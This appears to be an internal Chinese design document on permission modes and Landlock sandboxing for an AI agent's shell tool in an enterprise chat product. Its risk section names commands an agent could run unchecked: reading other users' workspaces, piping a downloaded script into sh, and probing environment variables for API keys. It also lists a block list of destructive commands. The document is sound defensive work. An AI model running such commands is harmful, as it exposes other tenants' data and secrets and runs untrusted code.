# 企业版权限模式（Permission Mode）迁移方案

> 状态：**第一、二期已实施**（UI 挂载 + full-access 降级开关 + Landlock 沙箱）
> 日期：2026-11
> 涉及模块：`packages/chat-list`（前端）、`enterprise-chat/server/src/services/agent-loop`（后端）、部署（Docker）

**实施记录：**

| 改动 | 文件 |
|---|---|
| A. 企业版 Composer 挂载 `PermissionModeSelect` | `packages/chat-list/components/chat-render/index.enter.tsx`（import + `leftActions`） |
| B. full-access 服务端降级开关 | `enterprise-chat/server/src/services/agent-loop/permissions.ts` 新增 `resolvePermissionMode()`；`loop.ts` 在构建 `toolCtx` 时调用。`SHELL_ALLOW_FULL_ACCESS=true` 才放行 full-access，客户端请求无法绕过 |
| C. Landlock 沙箱 | C helper `enterprise-chat/server/landlock/landlock-exec.c`（Dockerfile builder 阶段编译进 `dist/landlock-exec`）；TS 集成 `tools/landlock.ts`（feature-detect + 命令包装）；`tools/shell.ts` full-access 分支用 helper 包装 exec；~~`resolvePermissionMode()` 要求 Landlock 可用才放行 full-access，否则降级 workspace-write~~（2026-12-11 修订：放开 Landlock 硬性要求，macOS 等无 Landlock 环境选完全权限不再降级、不再弹卡） |

**full-access 放行条件（2026-12-11 修订）：** 仅 `SHELL_ALLOW_FULL_ACCESS=true`（管理员环境变量，客户端请求无法绕过）。Landlock 不再作为放行门槛：可用的 Linux 部署上 shell 工具照旧自动包裹内核沙箱；不可用的环境（macOS 等）完全放行，仅硬黑名单（BLOCKED_PATTERNS）兜底，部署管理员开启该变量即接受无沙箱风险。未开启开关时降级 workspace-write，保留交互式审批卡。

## 1. 背景与目标

桌面版首页（`packages/chat-list/components/chat-render/index.tsx`）在 Composer 左下角提供
`PermissionModeSelect` 权限选择组件（三档：read-only / workspace-write / full-access），
选择持久化在 localStorage（key `sally-permission-mode`），每次 run 开始时由 agent-loop 客户端
（`plugins/sally-chat/server-agent-loop-ui.tsx:541`）随请求体发送 `permissionMode`，服务端在
shell 工具中按档位做门控。

企业版入口（`packages/chat-list/components/chat-render/index.enter.tsx`）目前没有挂载该组件，
但**后端链路已经完整支持**：

- 客户端：企业版插件 `plugins/sally-chat/index.enter.tsx` 继承 `SallyServerAgentLoop`，
  复用同一份发送逻辑，无需改动；
- 服务端：`enterprise-chat/server/src/services/agent-loop/loop.ts:179` 接收
  `body.permissionMode`，`tools/shell.ts:105` 实现三档门控（与桌面版相同）；
- i18n：`packages/chat-list/locales/language/*/agent.json` 已含 `permission_mode.*` 文案，
  组件内有 fallback 兜底。

**目标：**

1. 企业版前端挂载权限选择组件（迁移 UI）；
2. 评估并收敛 full-access 在企业版多租户环境下的安全风险；
3. 将 full-access 的语义收敛为「项目目录内免审批，目录外内核级拒绝」。

## 2. 现状分析

### 2.1 已有的隔离（无需开发）

| 层 | 现状 |
|---|---|
| 内置文件工具（file_read / file_edit / file_map 等） | 已完全限制在项目目录。`loop.ts:265` 每次 run 创建 `createEnterprisePathSandbox(body.projectRoot)`，`loop.ts:257` 强制要求 `projectRoot`，越界返回 403（`utils/sandbox.ts:101`） |
| shell 的 cwd | 默认项目目录；`args.cwd` 经 `validatePathSafe` 校验（`shell.ts:78`） |
| 容器权限 | Dockerfile `USER enterprise`，非 root 运行 |
| shell 硬黑名单 | `BLOCKED_PATTERNS`：sudo、`rm -rf /`、delegate bomb、mkfs、shutdown/reboot |

### 2.2 风险点：shell 命令本身

shell 工具通过 `exec` 在登录 shell 中执行，路径沙箱只约束 cwd 参数，**不约束命令的实际行为**。
full-access 模式下免审批，模型可以：

- `cat /data/workspaces/其他用户/...` → 跨用户数据泄露（所有用户 workspace 同在 `DATA_DIR` 下）；
- `curl http://.../x.sh | sh`、探测环境变量（含 API keys）、写 `/tmp`、读服务端配置。

静态命令分析（黑名单/正则）**无法可靠防住**上述行为（base64、变量拼接、管道均可绕过），
只能作为 UX 层的辅助。

## 3. 方案设计

整体路线（经评审精简为两期，跳过"静态命令校验"层）：

| 层 | 内容 | 期次 | 状态 |
|---|---|---|---|
| A. UI 迁移 | 企业版入口挂载 `PermissionModeSelect` | 本期 | ✅ 已实施 |
| B. full-access 服务端降级开关 | 环境变量控制，老内核/未启用沙箱时兜底 | 本期 | ✅ 已实施 |
| C. Landlock 沙箱 | 内核级文件系统隔离，full-access 真正限制在项目目录 | 下期 | ✅ 已实施 |
| ~~D. 静态命令校验~~ | ~~正则约束命令路径~~ | 取消（被 C 取代，仅保留现有 BLOCKED_PATTERNS） | — |

### 3.1 本期：UI 迁移 + 降级开关

#### A. 企业版入口挂载组件

文件：`packages/chat-list/components/chat-render/index.enter.tsx`

```tsx
import PermissionModeSelect from 'chat-list/components/permission-mode-select';

const composerActions = {
  rightActions: [ /* 现状不变 */ ],
  leftActions: [
    { children: <PermissionModeSelect /> },
    // { children: <MCPManagerAction ... /> }, // 维持现状
  ],
};
```

`chat-page.tsx` 通过 `import ChatRender from 'chat-list/components/chat-render'` 引用，
企业版构建走 `.enter` 解析，仅改此文件，不影响桌面版。

#### B. full-access 服务端降级开关

文件：`enterprise-chat/server/src/services/agent-loop/loop.ts`（或 `tools/shell.ts` 读取处）

- 新增环境变量 `SHELL_ALLOW_FULL_ACCESS`（默认 `false`）；
- 为 `false` 时，服务端将 `body.permissionMode === 'full-access'` 降级为
  `'workspace-write'`（保留审批卡，当前默认且体验尚可）；
- 前端 UI 通过服务端配置接口（如 `server-config`）获知是否可用 full-access，
  不可用时隐藏该选项（`PermissionModeSelect` 需小幅改造支持传入可用档位，
  或第一期先仅靠服务端降级兜底、UI 稍后跟进）。

该开关是 full-access 的**唯一放行门槛**（2026-12-11 修订：Landlock 不再作为放行条件，沙箱不可用的环境完全放行、仅硬黑名单兜底）。

### 3.2 下期：Landlock 沙箱（核心）

#### 为什么不是 bubblewrap

bwrap 无特权模式依赖 unprivileged user namespaces（`clone(CLONE_NEWUSER)`），
而 Docker 默认 seccomp profile 拦截该系统调用。启用它需要
`seccomp=unconfined + SYS_ADMIN`（反而削弱容器安全）或 setuid bwrap（同样被拦）。

#### 为什么是 Landlock

Linux 5.13+ 的 Landlock LSM：

- 普通系统调用即可启用，**不需要 capability、不需要改 Docker 的 seccomp/AppArmor**，
  现有容器与 docker-compose.yml 原样部署；
- 进程声明"仅允许访问这些路径"，限制对**自身及全部子进程**生效，shell 命令自然被继承；
- 语义与 bwrap 基本等价，实现 full-access = 项目目录内免审批，目录外内核级拒绝。

#### 实现要点（已实施）

```
shell.ts 执行命令时：
  1. 运行时真探测 Landlock：执行 dist/landlock-exec --probe（真实调用
     landlock_create_ruleset），exit 0 = 可用 / 126 = 内核不支持，结果缓存；
     注意不能只看内核版本号——如 Docker Desktop 的 linuxkit 内核报 6.x
     但未编译 Landlock（ENOSYS）；
  2. 探测可用时（与 permissionMode 无关）：
     exec 前套一层 landlock-exec（允许集 = 项目根 + workspace 根 + /tmp +
     用户家目录，只读 /usr /bin /lib /etc 等运行必需路径），再 exec 用户命令；
  3. 探测不可用 → 不包裹沙箱直接执行（2026-12-11 修订：不再降级，
     full-access 是否放行只看 SHELL_ALLOW_FULL_ACCESS 开关）。
```

- Helper 为零依赖 C 程序（系统调用号与结构体内联，任何工具链可编译），
  Dockerfile builder 阶段 `cc -O2 -o dist/landlock-exec landlock/landlock-exec.c`
  编译进镜像；`SHELL_LANDLOCK=off` 可强制关闭；
- Landlock 是纯文件系统控制；网络隔离可选（文件已隔离，泄露面已很小），
  如需要可另用 Docker network namespace 限制；
- 部署要求：宿主机内核 ≥ 5.13 且编译了 `CONFIG_SECURITY_LANDLOCK`
  （Ubuntu 22.04 / Debian 12 / RHEL 9 默认满足；容器共享宿主机内核）。
  上线前在部署机执行 `dist/landlock-exec --probe` 确认（exit 0 即可用）；
  不可用时命令不包沙箱直接执行（2026-12-11 修订：不再降级，管理员开关即责任边界）。

#### 各层关系

- Landlock 管"能做什么"（技术隔离）；
- workspace-write 的审批卡管"要不要先问用户"（交互策略），与沙箱正交，不受影响；
- 降级开关（B）管治理：管理员可彻底禁用 full-access（2026-12-11 修订后它也是唯一放行门槛）。

## 4. 权限语义（迁移后）

| 模式 | 企业版行为 |
|---|---|
| read-only | 非 read-only shell 命令直接拒绝，不弹审批卡 |
| workspace-write（默认） | 项目内写操作放行；高风险命令弹审批卡；trust:true / always-allow 前缀规则生效 |
| full-access | 审批卡跳过；Landlock 可用时命令被限制在项目目录 + workspace 根内，不可用时无沙箱直接执行；硬黑名单仍生效；`SHELL_ALLOW_FULL_ACCESS=false` 时降级为 workspace-write |

## 5. 验证清单

1. 企业版聊天页 Composer 左下角出现权限下拉，默认 workspace-write；
2. read-only：让 agent 执行写命令 → 被拒绝并提示切换模式；
3. workspace-write：出现审批卡片；allow-run 后同前缀命令 trust:true 生效；
4. full-access：出现风险确认弹窗；确认后命令免审批执行；
5. Landlock 生效后：full-access 下 `cat /etc/hostname` 等越界命令被内核拒绝；
6. `SHELL_ALLOW_FULL_ACCESS=false` 时：服务端降级，UI（如已跟进）隐藏该选项；
7. 刷新页面选择持久化；切换语言文案正常；
8. 桌面版回归：`chat-render/index.tsx` 行为不变。

## 6. 风险与备注

- Landlock 仅 Linux 可用；macOS/Windows 环境不包裹沙箱（2026-12-11 修订后不再降级，硬黑名单兜底）；
- Landlock helper 需要用 Node 原生绑定（如 npm `landlock` 包）或小型
  Go/C helper 二进制（delegate → restrict → exec），二进制方式更可控；
- 审批卡、allow-run 前缀规则、hard blocklist 等既有机制不动；
- localStorage 按浏览器隔离，企业版多用户 Web 场景天然按用户隔离；
  如需按用户/项目服务端持久化，可作为后续增强（user 表加字段 + GET/PUT 接口）。

## 7. 补记：三档重构词汇映射（2026-12-27）

权限模式已从 read-only / workspace-write / full-access 重构为 manual / auto / full-access
（详见 `permission-mode-v2-design.md`），本文中的旧词汇按以下映射理解：

| 旧档位 | 新档位 | 语义变化 |
|---|---|---|
| read-only | （移除，由 manual 覆盖） | 不再有硬拒绝档；只读保障由 explore 子代理的 `readOnly` 布尔字段承担，与档位解耦 |
| workspace-write | manual / auto（新默认） | 项目内文件操作（mkdir/touch/cp/mv/ln 等）两档均免卡；差异收敛在灰色地带（risk=unknown）：manual 一律弹卡，auto 默认沙箱内直接执行、模型显式 `trust:false` 才弹卡（2026-12-28 修订，见 v2 文档 §2.1） |
| full-access | full-access（不变） | 降级目标从 workspace-write 改为 manual |

本文 §4、§5 中的旧档位描述均为历史记录，以本表和 v2 文档为准。
